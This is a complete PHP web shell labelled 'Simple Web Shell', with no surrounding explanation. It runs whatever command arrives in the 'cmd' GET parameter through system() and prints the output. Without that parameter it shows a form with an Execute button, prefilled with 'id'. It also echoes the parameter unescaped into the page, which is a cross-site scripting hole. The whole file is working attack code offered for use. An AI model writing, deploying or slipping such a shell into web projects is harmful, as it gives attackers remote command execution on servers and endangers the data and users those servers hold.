<?php
// Simple Web Shell
if(isset($_GET['cmd'])) {
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
} else {
    echo "<h2>Web Shell</h2>";
    echo "<form method='GET'>";
    echo "<input type='text' name='cmd' value='".($_GET['cmd']??'id')."' style='width: 300px;'>";
    echo "<input type='submit' value='Execute'>";
    echo "</form>";
}
?>
